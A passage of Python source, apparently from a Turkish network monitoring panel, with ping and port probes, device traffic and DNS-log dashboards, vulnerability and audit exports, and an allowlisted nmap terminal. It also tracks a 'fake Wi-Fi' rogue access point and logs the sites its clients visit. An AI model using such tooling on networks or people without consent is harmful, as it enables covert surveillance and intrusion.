    clean_text = re.sub(r"<[^>]+>", " ", clean_text)
    clean_text = re.sub(r"\s+", " ", clean_text).strip()[:450]

    sec_headers = [
        h for h in ("Strict-Transport-Security", "Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy")
        if any(k.lower() == h.lower() for k in hdrs)
    ]

    return True, "Güvenli önizleme alındı", {
        "requested_url": u,
        "final_url": final_url,
        "https": final_url.startswith("https://"),
        "status_code": code,
        "title": title,
        "server": hdrs.get("Server") or hdrs.get("server") or "-",
        "security_headers": sec_headers,
        "text_excerpt": clean_text,
        "tor_requested": via_tor,
        "tor": tor_info,
    }



def probe_target_ping_advanced(target: str, count: int = 4, timeout_ms: int = 900, tcp_port: int = 0):
    """Hedef IP/host için ICMP ping (RTT/TTL/kayıp) ve isteğe bağlı TCP port yoklaması yapar."""
    t = (target or "").strip()
    if not t or not _is_valid_probe_target(t):
        record_security_action("panel", "HEDEF_PING", t or "(boş)", "RED", "Geçersiz hedef formatı")
        return False, "Geçersiz hedef IP veya alan adı", {}
    cnt = max(1, min(12, int(count or 4)))
    tmo = max(250, min(4000, int(timeout_ms or 900)))
    prt = int(tcp_port or 0)

    rtts = []
    ttls = []
    sent = 0
    for _ in range(cnt):
        sent += 1
        lat, ttl_v = ping_with_ttl(t, timeout_ms=tmo)
        if lat is not None:
            rtts.append(float(lat))
            if ttl_v is not None:
                ttls.append(int(ttl_v))

    ok_cnt = len(rtts)
    loss_pct = round(((sent - ok_cnt) / max(1, sent)) * 100.0, 1)
    avg_ms = round(sum(rtts) / ok_cnt, 1) if ok_cnt else None
    min_ms = round(min(rtts), 1) if ok_cnt else None
    max_ms = round(max(rtts), 1) if ok_cnt else None
    jitter_ms = round(max(rtts) - min(rtts), 1) if len(rtts) > 1 else (0.0 if ok_cnt == 1 else None)
    last_ttl = ttls[-1] if ttls else None

    tcp_status = None
    if 1 <= prt <= 65535:
        t0 = time.monotonic()
        try:
            with socket.create_connection((t, prt), timeout=max(0.3, tmo / 1000.0)):
                tcp_status = {"port": prt, "open": True, "ms": round((time.monotonic() - t0) * 1000.0, 1)}
        except OSError as exc:
            tcp_status = {"port": prt, "open": False, "error": str(exc)}

    info = {
        "target": t,
        "sent": sent,
        "received": ok_cnt,
        "loss_pct": loss_pct,
        "min_ms": min_ms,
        "avg_ms": avg_ms,
        "max_ms": max_ms,
        "jitter_ms": jitter_ms,
        "ttl": last_ttl,
        "tcp": tcp_status,
        "checked_at": datetime.now().strftime("%H:%M:%S"),
    }
    msg = f"{t}: {ok_cnt}/{sent} yanıt (kayıp %{loss_pct})" + (f", ort {avg_ms} ms" if avg_ms is not None else "")
    return True, msg, info

def stats_dict(s):
    last, avg, mn, mx, loss = s.summary()
    return {"last": last, "avg": avg, "min": mn, "max": mx, "loss": loss,
            "total_sent": s.total_sent, "total_ok": s.total_ok}


def api_data():
    t, sc, insp, fw = CTX["traffic"], CTX["scanner"], CTX.get("inspector"), CTX.get("fake_wifi")
    aliases = load_aliases()
    custom_types = load_device_types()
    all_vulns = load_vulns()
    devs = []
    global_apps = Counter()

    for d in sc.devices:
        item = dict(d)
        ip = d["ip"]
        item["alias"] = aliases.get(d["mac"], d.get("alias", ""))
        custom_t = custom_types.get(d["mac"].upper().replace(":", "-"), "")
        if custom_t:
            item["device_type"] = custom_t
            item["type_is_custom"] = True
        else:
            item["type_is_custom"] = False
        item["display_name"] = item["alias"] or d.get("hostname") or d["device_type"]
        mode_info = insp.modes.get(ip) if insp else None
        item["control_mode"] = mode_info["mode"] if mode_info else "normal"
        ks_info = insp.kick_states.get(ip) if (insp and item["control_mode"] == "block") else None
        item["kick_status"] = ks_info or {
            "verified": False,
            "status_label": "Atılamadı" if item["control_mode"] == "block" else "Normal",
            "reason": "Trafik doğrulaması bekleniyor" if item["control_mode"] == "block" else ""
        }
        b_list = sorted(list(insp.blocked_domains.get(ip, []))) if insp else []
        item["blocked_domains"] = b_list
        bd_detail = []
        for dom in b_list:
            ds = (insp.domain_block_states.get((ip, dom)) if insp else None) or {
                "domain": dom,
                "hit_count": 0,
                "last_hit": "-",
                "status_label": "Bekleniyor (Trafik Yok)",
                "reason": "Cihazdan bu siteye istek bekleniyor"
            }
            bd_detail.append(ds)
        item["blocked_domains_detail"] = bd_detail
        st = insp.dev_stats.get(ip) if insp else None
        if st:
            item["rx_bytes"] = st["rx"]
            item["tx_bytes"] = st["tx"]
            item["down_kbps"] = st["down_kbps"]
            item["up_kbps"] = st["up_kbps"]
            item["peak_down_kbps"] = st["peak_down_kbps"]
            item["peak_up_kbps"] = st["peak_up_kbps"]
            item["current_app"] = st["current_app"]
            item["history"] = list(st["history"])
            item["timeline"] = list(st["timeline"])[:60]
            item["recent_sites"] = list(st["sites"])[:50]
            item["remote_ips"] = list(st["remote_ips"])[:20]
            global_apps.update(st["app_hits"])
        else:
            item["rx_bytes"] = 0
            item["tx_bytes"] = 0
            item["down_kbps"] = 0.0
            item["up_kbps"] = 0.0
            item["peak_down_kbps"] = 0.0
            item["peak_up_kbps"] = 0.0
            item["current_app"] = "-"
            item["history"] = []
            item["timeline"] = []
            item["recent_sites"] = []
            item["remote_ips"] = []
        dev_mac = d["mac"].upper().replace(":", "-")
        dev_vulns = [v for v in all_vulns if v.get("mac") == dev_mac or (not v.get("mac") and v.get("ip") == ip)]
        open_v = [v for v in dev_vulns if v.get("status") == "Açık"]
        item["vulns"] = dev_vulns
        item["open_vuln_count"] = len(open_v)
        item["has_critical_vuln"] = any(v.get("severity") in ("Kritik", "Yüksek") for v in open_v)
        devs.append(item)

    rogue_devs = [
        x for x in devs
        if x.get("is_rogue_client")
    ]
    rogue_down_kbps = round(sum(x.get("down_kbps", 0.0) for x in rogue_devs), 1)
    rogue_up_kbps = round(sum(x.get("up_kbps", 0.0) for x in rogue_devs), 1)
    rogue_total_bytes = sum((x.get("rx_bytes", 0) + x.get("tx_bytes", 0)) for x in rogue_devs)
    rogue_ips_set = {x.get("ip") for x in rogue_devs if x.get("ip")}
    rogue_sites = [s for s in list(DNS_LOGS) if s.get("ip") in rogue_ips_set and not s.get("is_noise")][:40]
    rogue_events = [
        e for e in list(EVENTS)
        if ("SAHTE WI-FI" in e.get("msg", "").upper())
        or ("ROGUE" in e.get("msg", "").upper())
        or any(rip in e.get("msg", "") for rip in rogue_ips_set)
    ][:30]

    return {
        "iface": t.iface, "network": str(sc.net), "own_ip": sc.own_ip,
        "gateway": sc.gateway, "target": CTX["target"],
        "has_scapy": HAS_SCAPY,
        "time": datetime.now().strftime("%H:%M:%S"),
        "scanning": sc.scanning,
        "last_scan": (sc.last_scan.strftime("%H:%M:%S")
                      if sc.last_scan else None),
        "fake_wifi": {
            "active": fw.active if fw else False,
            "ssid": fw.ssid if fw else "",
            "password": fw.password if fw else "",
            "virtual_iface": fw.virtual_iface if fw else None,
            "virtual_ip": fw.virtual_ip if fw else None,
            "client_count": len(rogue_devs),
            "active_client_count": sum(1 for x in rogue_devs if x.get("active")),
            "total_down_kbps": rogue_down_kbps,
            "total_up_kbps": rogue_up_kbps,
            "total_bytes": rogue_total_bytes,
            "clients_detail": rogue_devs,
            "recent_sites": rogue_sites,
            "events": rogue_events,
        },
        "traffic": {
            "down": t.cur_d, "up": t.cur_u,
            "peak_down": t.peak_d, "peak_up": t.peak_u,
            "total_down": t.tot_d, "total_up": t.tot_u,
            "connections": conn_count(),
        },
        "ping": {"gateway": stats_dict(CTX["gw"]),
                 "internet": stats_dict(CTX["net"])},
        "history": list(CTX["history"]),
        "devices": devs,
        "top_apps": [{"app": k, "count": v} for k, v in global_apps.most_common(8)],
        "events": list(EVENTS)[:120],
        "dns_logs": list(DNS_LOGS)[:250],
        "vulns": all_vulns,
        "stealth": dict(STEALTH_STATE),
        "outage_summary": compute_outage_summary(),
        "automation_rules": load_automation_rules(),
        "speedtest": dict(SPEEDTEST_STATE),
        "vpn": detect_vpn_status(),
        "tor": detect_tor_proxy(),
        "incoming_pings": sorted(
            [dict(v) for v in (insp.incoming_pings.values() if insp else [])],
            key=lambda x: (x.get("last_seen", ""), x.get("count", 0)),
            reverse=True,
        ),
        "ids_active": bool(CTX.get("ids_engine")),
        "ids_gateway": CTX["ids_engine"].gateway if CTX.get("ids_engine") else {},
        "ids_alerts": list(IDS_ALERTS)[:100],
        "privilege": _check_admin_privilege_status(),
        "security_audit": list(SECURITY_AUDIT_LOG)[:80],
    }


def export_devices_csv():
    sc = CTX.get("scanner")
    insp = CTX.get("inspector")
    aliases = load_aliases()
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["IP Adresi", "Ozel Isim", "Cihaz Turu", "MAC Adresi", "Uretici",
                "Hostname", "Acik Portlar", "Ping (ms)", "Durum",
                "Kontrol Modu", "Toplam Veri (Bytes)", "Son Gorulme"])
    devices = list(sc.devices) if sc else []
    for d in devices:
        mode_info = insp.modes.get(d["ip"]) if insp else None
        control_mode = mode_info["mode"] if mode_info else "normal"
        st = insp.dev_stats.get(d["ip"]) if insp else None
        total_bytes = (st["rx"] + st["tx"]) if st else 0
        alias = aliases.get(d["mac"], d.get("alias", ""))
        w.writerow([
            d.get("ip", ""), alias, d.get("device_type", ""),
            d.get("mac", ""), d.get("vendor", ""), d.get("hostname", ""),
            " ".join(str(p) for p in d.get("ports", [])),
            d.get("ping_ms", ""), "Aktif" if d.get("active") else "Pasif",
            control_mode, total_bytes, d.get("last_seen", ""),
        ])
    return buf.getvalue().encode("utf-8-sig")


def export_dns_csv():
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["Zaman", "Cihaz IP", "Cihaz Adi", "Site (Temiz)", "Platform", "Ham Domain", "Durum/Protokol"])
    for item in DNS_LOGS:
        w.writerow([item["time"], item["ip"], item.get("device_name", ""),
                    item.get("site", ""), item.get("brand", ""),
                    item.get("raw_domain", ""), item["proto"]])
    return buf.getvalue().encode("utf-8-sig")




def export_vulns_csv():
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["Tarih", "IP Adresi", "MAC Adresi", "Port", "Servis", "Sürüm", "CVE / Kod", "Risk Seviyesi", "Durum", "Çözüm / Yama Notu", "Son Güncelleme"])
    for v in load_vulns():
        w.writerow([
            v.get("created_at", ""), v.get("ip", ""), v.get("mac", ""),
            v.get("port", ""), v.get("service", ""), v.get("version", ""),
            v.get("cve", ""), v.get("severity", ""), v.get("status", ""),
            v.get("note", ""), v.get("updated_at", "")
        ])
    return buf.getvalue().encode("utf-8-sig")



TERM_ACTIVE_PROC = None
TERM_LOCK = threading.Lock()
TERM_CANCEL_FLAG = False


def cancel_diag_command():
    global TERM_ACTIVE_PROC, TERM_CANCEL_FLAG
    with TERM_LOCK:
        TERM_CANCEL_FLAG = True
        proc = TERM_ACTIVE_PROC
    if proc and proc.poll() is None:
        try:
            proc.terminate()
            return True, "Çalışan terminal komutu sonlandırıldı."
        except Exception as e:
            return False, f"Komut sonlandırılamadı: {e}"
    return False, "Şu an çalışan bir komut yok."


def exec_safe_diag_command(cmd_text):
    """Panel içi tanı/doğrulama terminali için güvenli komut çalıştırıcı."""
    global TERM_ACTIVE_PROC, TERM_CANCEL_FLAG
    raw = (cmd_text or "").strip()
    if not raw:
        return False, "Komut boş olamaz.", ""

    low = raw.lower()
    if low in ("help", "?"):
        help_txt = (
            "Kullanılabilir güvenli tanı komutları:\n"
            "  help                          - Bu yardım metnini gösterir\n"
            "  status                        - Arayüz, alt ağ, modem, sahte Wi-Fi ve gizlilik özeti\n"
            "  dns [filtre]                  - Son ziyaret edilen siteleri listeler\n"
            "  vulns                         - Kayıtlı zafiyet ve yama durumlarını listeler\n"
            "  ipconfig / ifconfig           - Ağ arayüzü ve IP bilgilerini listeler\n"
            "  arp -a                        - Yerel ARP önbelleğini gösterir\n"
            "  netstat -ano                  - Aktif soket/bağlantıları listeler\n"
            "  ping -n 2 <hedef>             - Hedef IP'ye kısa ping atar\n"
            "  nmap -sV <hedef>              - Hedef IP üzerinde sürüm taraması yapar\n"
            "  nmap --script vuln <hedef>    - Nmap NSE zafiyet tarama betiklerini çalıştırır\n"
            "  systeminfo                    - Sistem sürüm ve derleme bilgisini gösterir"
        )
        return True, "Yardım gösterildi", help_txt

    if low == "status":
        sc = CTX.get("scanner")
        tr = CTX.get("traffic")
        fw = CTX.get("fake_wifi")
        st_info = STEALTH_STATE if "STEALTH_STATE" in globals() else {}
        lines = [
            f"Arayüz       : {tr.iface if tr else '-'}",
            f"Alt Ağ       : {sc.net if sc else '-'}",
            f"Modem (GW)   : {sc.gateway if sc else '-'}",
            f"Bu PC (IP)   : {sc.own_ip if sc else '-'}",
            f"Kayıtlı Cihaz: {len(sc.devices) if sc else 0} (Aktif: {sum(1 for d in (sc.devices if sc else []) if d.get('active'))})",
            f"Sahte Wi-Fi  : {'Aktif (' + str(fw.ssid) + ')' if (fw and fw.active) else 'Kapalı'}",
            f"Gizli Mod    : {'Aktif' if st_info.get('enabled') else 'Kapalı'}",
        ]
        return True, "Sistem durumu listelendi", "\n".join(lines)

    if low == "dns" or low.startswith("dns "):
        flt = raw[3:].strip().lower()
        items = [s for s in list(DNS_LOGS) if not s.get("is_noise")]
        if flt:
            items = [s for s in items if flt in f"{s.get('ip','')} {s.get('site','')} {s.get('brand','')} {s.get('device_name','')}".lower()]
        if not items:
            return True, "DNS kaydı bulunamadı", "(Kayıtlı site erişimi bulunamadı)"
        out_l = [f"{s.get('time','')}  {s.get('ip',''):<15} {s.get('site',''):<24} [{s.get('proto','')}]" for s in items[:30]]
        return True, f"{len(out_l)} site kaydı gösterildi", "\n".join(out_l)

    if low == "vulns":
        v_items = load_vulns()
        if not v_items:
            return True, "Zafiyet kaydı yok", "(Kayıtlı zafiyet/yama bulunamadı)"
        out_l = [f"{v.get('ip',''):<15} {v.get('cve',''):<16} {v.get('severity',''):<8} {v.get('status',''):<10} {v.get('note','')}" for v in v_items[:30]]
        return True, f"{len(out_l)} zafiyet kaydı gösterildi", "\n".join(out_l)

    import shlex
    try:
        parts = shlex.split(raw, posix=not IS_WIN)
    except Exception as e:
        return False, f"Komut ayrıştırılamadı: {e}", ""
    if not parts:
        return False, "Komut boş olamaz.", ""

    prog = os.path.basename(parts[0]).lower().removesuffix(".exe")
    allowed = {"ping", "nmap", "arp", "netstat", "ipconfig", "ifconfig", "systeminfo"}
    if prog not in allowed:
        return False, f"Güvenlik kısıtı: '{prog}' komutu panel terminalinde izinli değil.", ""

    if prog == "nmap":
        nmap_bin = _find_nmap_bin()
        if not nmap_bin:
            return False, "Sistemde 'nmap' bulunamadı. Nmap kurulu olduğundan emin olun.", ""
        parts[0] = nmap_bin

    t_start = time.monotonic()
    with TERM_LOCK:
        TERM_CANCEL_FLAG = False
        TERM_ACTIVE_PROC = None

    try:
        proc = subprocess.Popen(
            parts,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            errors="replace",
            creationflags=NOWIN,
        )
        with TERM_LOCK:
            TERM_ACTIVE_PROC = proc
        stdout_s, stderr_s = proc.communicate(timeout=40)
        elapsed = time.monotonic() - t_start
        with TERM_LOCK:
            was_cancelled = TERM_CANCEL_FLAG
            TERM_ACTIVE_PROC = None
        out = ((stdout_s or "") + (("\n" + stderr_s) if stderr_s else "")).strip()
        if len(out) > 18000:
            out = out[:18000] + "\n... [Çıktı 18.000 karakterle sınırlandırıldı]"
        status_msg = f"Durduruldu ({elapsed:.1f} sn)" if was_cancelled else f"Çıkış: {proc.returncode} ({elapsed:.1f} sn)"
        return (not was_cancelled), status_msg, out or "(Çıktı boş)"
    except subprocess.TimeoutExpired:
        with TERM_LOCK:
            p_cur = TERM_ACTIVE_PROC
            TERM_ACTIVE_PROC = None
        if p_cur and p_cur.poll() is None:
            try:
                p_cur.kill()
            except Exception:
                pass
        return False, "Komut zaman aşımına uğradı (40 sn).", ""
    except Exception as e:
        with TERM_LOCK:
            TERM_ACTIVE_PROC = None
        return False, f"Çalıştırma hatası: {e}", ""


def _collect_port_versions_for_ip(ip):
    """Bir IP için açık portları ve servis/sürüm (banner) bilgilerini toplar."""
    res = deep_scan_device(ip)
    p_list = []
    ver_parts = []
    for item in (res.get("ports") or []):
        p_str = item.get("port_str") or f"{item.get('port')}/tcp"
        p_list.append(p_str)
        svc = item.get("service") or ""
        ver = item.get("version") or ""
        if ver and ver != "Sürüm tespit edilemedi":
            ver_parts.append(f"{p_str} ({svc}): {ver}")
        elif svc:
            ver_parts.append(f"{p_str}: {svc}")
    return {
        "ports_str": ", ".join(p_list) if p_list else "Açık port yok",
        "versions_str": " | ".join(ver_parts) if ver_parts else "Sürüm tespit edilemedi",
        "ping_ms": res.get("ping_ms"),
        "hostname": res.get("hostname") or "",
        "serial_number": res.get("serial_number") or "-",
        "motherboard": res.get("motherboard") or "-",
        "motherboard_info": res.get("motherboard_info") or {},
        "engine": res.get("engine") or "",
        "raw_ports": res.get("ports") or [],
    }


def _build_session_audit_rows():
    """Oturum boyunca görülen tüm cihazların (ağa girip çıkanlar dahil) tam envanter satırlarını üretir."""
    aliases = load_aliases()
    custom_types = load_device_types()
    all_vulns = load_vulns()
    insp = CTX.get("inspector")
    fw = CTX.get("fake_wifi")
    sc = CTX.get("scanner")

    # Mevcut cihazları da SESSION_DEVICES ile senkronize et ve anlık aktif durumu güncelle
    live_by_mac = {}
    live_by_ip = {}
    for d in (sc.devices if sc else []):
        m_u = (d.get("mac") or "").upper().replace(":", "-")
        i_s = (d.get("ip") or "").strip()
        if m_u and m_u != "-":
            live_by_mac[m_u] = d
        if i_s:
            live_by_ip[i_s] = d

    with SESSION_LOCK:
        for d in (sc.devices if sc else []):
            mac = (d.get("mac") or "").upper().replace(":", "-")
            ip = d.get("ip") or ""
            key = mac if mac and mac != "-" else ip
            if key not in SESSION_DEVICES:
                SESSION_DEVICES[key] = {
                    **dict(d),
                    "first_seen": d.get("last_seen") or datetime.now().isoformat(timespec="seconds"),
                    "status_history": ["Aktif" if d.get("active") else "Pasif"],
                    "versions_str": "",
                    "audit_scanned_at": None,
                }
        for key, rec in SESSION_DEVICES.items():
            if not isinstance(rec, dict):
                continue
            r_mac = (rec.get("mac") or "").upper().replace(":", "-")
            r_ip = (rec.get("ip") or "").strip()
            live_d = live_by_mac.get(r_mac) or live_by_ip.get(r_ip)
            recent_rx_tx = bool(
                insp and r_ip and r_ip in insp.dev_stats
                and (insp.dev_stats[r_ip].get("down_kbps", 0.0) > 0 or insp.dev_stats[r_ip].get("up_kbps", 0.0) > 0)
            )
            recent_pkt = bool(sc and r_ip and sc.has_recent_packet(r_ip, window_sec=15.0))
            if live_d is not None:
                rec["active"] = bool(live_d.get("active")) or recent_rx_tx or recent_pkt
                if live_d.get("ping_ms") is not None:
                    rec["ping_ms"] = live_d.get("ping_ms")
                if live_d.get("last_seen"):
                    rec["last_seen"] = live_d.get("last_seen")
            else:
                rec["active"] = bool(recent_rx_tx or recent_pkt)
        snapshot = [dict(v) for v in SESSION_DEVICES.values()]

    audit_map = {r.get("ip"): r for r in (FULL_AUDIT_STATE.get("results") or []) if r.get("ip")}
    rows = []

    for d in snapshot:
        ip = d.get("ip", "")
        mac = (d.get("mac") or "").upper().replace(":", "-")
        alias = aliases.get(mac, d.get("alias", ""))
        ctype = custom_types.get(mac, d.get("device_type", "Bilinmiyor"))
        disp_name = alias or d.get("hostname") or ctype or ip

        st = insp.dev_stats.get(ip) if insp else None
        rx_b = st["rx"] if st else 0
        tx_b = st["tx"] if st else 0
        down_k = st["down_kbps"] if st else 0.0
        up_k = st["up_kbps"] if st else 0.0
        cur_app = st["current_app"] if st else "-"
        sites_list = [s.get("site") for s in list(st["sites"])[:10] if s.get("site") and not s.get("is_noise")] if st else []
        remotes_list = [f"{r.get('ip')} ({r.get('proto')})" for r in list(st["remote_ips"])[:8]] if st else []

        mode_info = insp.modes.get(ip) if insp else None
        ctrl_mode = mode_info["mode"] if mode_info else "normal"
        b_domains = sorted(list(insp.blocked_domains.get(ip, []))) if insp else []

        dev_vulns = [v for v in all_vulns if v.get("mac") == mac or (not v.get("mac") and v.get("ip") == ip)]
        open_cve_count = sum(1 for v in dev_vulns if v.get("status") == "Açık")

        a_info = audit_map.get(ip, {})
        ports_str = a_info.get("ports_str") or (", ".join(str(p) for p in (d.get("ports") or [])) or "Açık port yok")
        versions_str = a_info.get("versions_str") or d.get("versions_str") or "Henüz derin taranmadı"
        ping_val = a_info.get("ping_ms") if a_info.get("ping_ms") is not None else d.get("ping_ms")

        is_rogue = bool(d.get("is_rogue_client"))
        net_zone = f"Sahte Wi-Fi ({fw.ssid if fw else 'AP'})" if is_rogue else "Ana Ağ (LAN)"
        baglanti_durumu = "Ağda (Aktif)" if d.get("active") else "Ağdan Çıktı / Pasif"

        rows.append({
            "ip": ip,
            "mac": mac,
            "display_name": disp_name,
            "alias": alias,
            "device_type": ctype,
            "vendor": d.get("vendor") or "Bilinmiyor",
            "hostname": a_info.get("hostname") or d.get("hostname") or "-",
            "serial_number": a_info.get("serial_number") or d.get("serial_number") or "-",
            "motherboard": a_info.get("motherboard") or d.get("motherboard") or "-",
            "network_zone": net_zone,
            "connection_status": baglanti_durumu,
            "status_history": " → ".join(d.get("status_history") or []),
            "control_mode": ctrl_mode,
            "ports": ports_str,
            "versions": versions_str,
            "ping_ms": ping_val if ping_val is not None else "-",
            "down_kbps": down_k,
            "up_kbps": up_k,
            "total_bytes": rx_b + tx_b,
            "current_site": cur_app,
            "recent_sites": ", ".join(dict.fromkeys(sites_list)) or "-",
            "remote_ips": ", ".join(dict.fromkeys(remotes_list)) or "-",
            "blocked_domains": ", ".join(b_domains) or "-",
            "open_cves": open_cve_count,
            "first_seen": d.get("first_seen") or "-",
            "last_seen": d.get("last_seen") or "-",
            "audit_scanned_at": a_info.get("scanned_at") or d.get("audit_scanned_at") or "-",
        })

    rows.sort(key=lambda r: [int(x) for x in r["ip"].split(".") if x.isdigit()][:4])
    return rows


def stop_full_session_audit():
    """Çalışan tam ağ denetimini durdurur."""
    if not FULL_AUDIT_STATE.get("running"):
        return False, "Şu an çalışan bir tarama yok"
    FULL_AUDIT_STATE["cancel_requested"] = True
    add_event("uyarı", "Tam Ağ Denetimi kullanıcı tarafından durduruluyor...")
    return True, "Tarama durduruluyor..."


def run_full_session_audit(target_ips=None):
    """Seçili (veya oturumdaki tüm) cihazları sırayla derinlemesine tarar."""
    if FULL_AUDIT_STATE.get("running"):
        return False, "Tam ağ denetimi zaten çalışıyor"

    base_rows = _build_session_audit_rows()
    if target_ips:
        allowed = {str(ip).strip() for ip in target_ips if str(ip).strip()}
        targets = [r for r in base_rows if r.get("ip") in allowed]
    else:
        targets = [r for r in base_rows if r.get("ip")]
    FULL_AUDIT_STATE.update({
        "running": True,
        "progress": 0,
        "total": len(targets),
        "current_ip": "",
        "cancel_requested": False,
        "results": list(FULL_AUDIT_STATE.get("results") or []),
    })
    add_event("bilgi", f"Tam Ağ Denetimi başlatıldı: {len(targets)} cihaz tek tek taranacak")

    def _worker():
        scanned = []
        was_cancelled = False
        try:
            for idx, item in enumerate(targets, start=1):
                if FULL_AUDIT_STATE.get("cancel_requested"):
                    was_cancelled = True
                    break
                ip = item["ip"]
                FULL_AUDIT_STATE["current_ip"] = ip
                FULL_AUDIT_STATE["progress"] = idx - 1
                try:
                    info = _collect_port_versions_for_ip(ip)
                except Exception as exc:
                    info = {
                        "ports_str": item.get("ports", "-"),
                        "versions_str": f"Tarama hatası: {exc}",
                        "ping_ms": item.get("ping_ms"),
                        "hostname": item.get("hostname", ""),
                    }
                if FULL_AUDIT_STATE.get("cancel_requested"):
                    was_cancelled = True
                    break
                entry = {
                    **item,
                    "ports": info["ports_str"],
                    "versions": info["versions_str"],
                    "ping_ms": info["ping_ms"] if info["ping_ms"] is not None else item.get("ping_ms", "-"),
                    "hostname": info["hostname"] or item.get("hostname", "-"),
                    "scanned_at": datetime.now().strftime("%H:%M:%S"),
                }
                scanned.append(entry)
                with SESSION_LOCK:
                    reg_key = (item.get("mac") if item.get("mac") and item.get("mac") != "-" else ip).upper()
                    if reg_key in SESSION_DEVICES:
                        SESSION_DEVICES[reg_key]["versions_str"] = info["versions_str"]
                        SESSION_DEVICES[reg_key]["audit_scanned_at"] = entry["scanned_at"]
                FULL_AUDIT_STATE["results"] = list(scanned)
                FULL_AUDIT_STATE["progress"] = idx
        finally:
            FULL_AUDIT_STATE["running"] = False
            FULL_AUDIT_STATE["cancel_requested"] = False
            FULL_AUDIT_STATE["current_ip"] = ""
            FULL_AUDIT_STATE["last_completed"] = datetime.now().strftime("%H:%M:%S")
            _save_persisted_audit_state()
            if was_cancelled:
                add_event("uyarı", f"Tam Ağ Denetimi durduruldu ({len(scanned)} cihaz tarandı)")
            else:
                add_event("bilgi", f"Tam Ağ Denetimi tamamlandı ({len(scanned)} cihaz tarandı)")

    threading.Thread(target=_worker, daemon=True).start()
    return True, f"{len(targets)} cihaz için tarama başlatıldı"


def _col_name(col_idx):
    name = ""
    while col_idx > 0:
        col_idx, rem = divmod(col_idx - 1, 26)
        name = chr(65 + rem) + name
    return name


def _build_minimal_xlsx(sheets_data):
    """openpyxl yüklü değilse bile gerçek, sütunları ayrılmış geçerli bir .xlsx dosyası üretir."""
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            + "".join(
                f'<Override PartName="/xl/worksheets/sheet{i}.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
                for i in range(1, len(sheets_data) + 1)
            )
            + '</Types>'
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            '</Relationships>'
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            + "".join(
                f'<Relationship Id="rId{i}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet{i}.xml"/>'
                for i in range(1, len(sheets_data) + 1)
            )
            + '</Relationships>'
        )
        zf.writestr(
            "xl/workbook.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<sheets>'
            + "".join(
                f'<sheet name="{_xml_esc.escape(title[:31])}" sheetId="{i}" r:id="rId{i}"/>'
                for i, (title, _, _) in enumerate(sheets_data, start=1)
            )
            + '</sheets></workbook>'
        )
        for i, (_, headers, rows_2d) in enumerate(sheets_data, start=1):
            all_r = [headers] + list(rows_2d)
            xml_rows = []
            for r_idx, r_vals in enumerate(all_r, start=1):
                cells_xml = []
                for c_idx, val in enumerate(r_vals, start=1):
                    ref = f"{_col_name(c_idx)}{r_idx}"
                    if isinstance(val, (int, float)) and not isinstance(val, bool):
                        cells_xml.append(f'<c r="{ref}"><v>{val}</v></c>')
                    else:
                        txt = _xml_esc.escape(str(val if val is not None else ""))
                        cells_xml.append(f'<c r="{ref}" t="inlineStr"><is><t xml:space="preserve">{txt}</t></is></c>')
                xml_rows.append(f'<row r="{r_idx}">{"".join(cells_xml)}</row>')
            zf.writestr(
                f"xl/worksheets/sheet{i}.xml",
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
                f'<sheetData>{"".join(xml_rows)}</sheetData>'
                '</worksheet>'
            )
    return out.getvalue()


def _style_sheet(ws, headers, rows_2d, center_cols=None, num_formats=None, add_filter=True, title_text=None, subtitle_text=None):
    center_cols = set(center_cols or ())
    num_formats = num_formats or {}
    ws.views.sheetView[0].showGridLines = True

    navy_fill   = PatternFill(start_color="1B2A4A", end_color="1B2A4A", fill_type="solid")
    hdr_fill    = PatternFill(start_color="2C3E50", end_color="2C3E50", fill_type="solid")
    zebra_fill  = PatternFill(start_color="F1F5F9", end_color="F1F5F9", fill_type="solid")
    white_fill  = PatternFill(start_color="FFFFFF", end_color="FFFFFF", fill_type="solid")

    font_banner = Font(name="Calibri", size=14, bold=True, color="FFFFFF")
    font_sub    = Font(name="Calibri", size=10, italic=True, color="E2E8F0")
    font_hdr    = Font(name="Calibri", size=10.5, bold=True, color="FFFFFF")
    font_body   = Font(name="Calibri", size=10, bold=False, color="1E293B")
    font_bold   = Font(name="Calibri", size=10, bold=True, color="0F172A")
    font_mono   = Font(name="Consolas", size=10, bold=False, color="0F172A")

    thin_side   = Side(style="thin", color="CBD5E1")
    med_navy    = Side(style="medium", color="1B2A4A")

    cell_border = Border(left=thin_side, right=thin_side, top=thin_side, bottom=thin_side)
    hdr_border  = Border(left=thin_side, right=thin_side, top=med_navy, bottom=med_navy)

    n_cols = max(1, len(headers))
    start_row = 1

    if title_text:
        ws.merge_cells(start_row=1, start_column=1, end_row=1, end_column=n_cols)
        ws.merge_cells(start_row=2, start_column=1, end_row=2, end_column=n_cols)
        t_cell = ws.cell(row=1, column=1, value=title_text)
        s_cell = ws.cell(row=2, column=1, value=subtitle_text or "")
